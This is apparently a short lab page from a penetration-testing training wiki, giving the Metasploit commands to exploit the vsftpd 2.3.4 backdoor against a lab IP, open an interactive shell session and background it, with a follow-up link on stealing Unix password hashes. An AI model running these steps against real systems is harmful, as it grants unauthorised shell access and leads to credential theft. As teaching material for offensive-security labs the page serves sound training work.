# vsftpd backdoor

## Pre requisites
[Intro to Nmap and Metasploit](Nmap-port-scanning-and-banner-grabbing)

## Intro

## Activity


vsftpd exploit
--------------
`search vsftpd`
`use exploit/unix/ftp/vsftpd_234_backdoor`
`set RHOST 192.168.99.100`
`show payloads`

`set payload cmd/unix/interact`

`show targets`
`show encoders`
`show nops`
`show evasion`


`exploit`

ctrl z to make it a background session, you will need this background
session for the extensions.

You can confirm the sessions you have with the

`sessions` command



## Extensions
[Steal unix hashes](steal-unix-hashes)

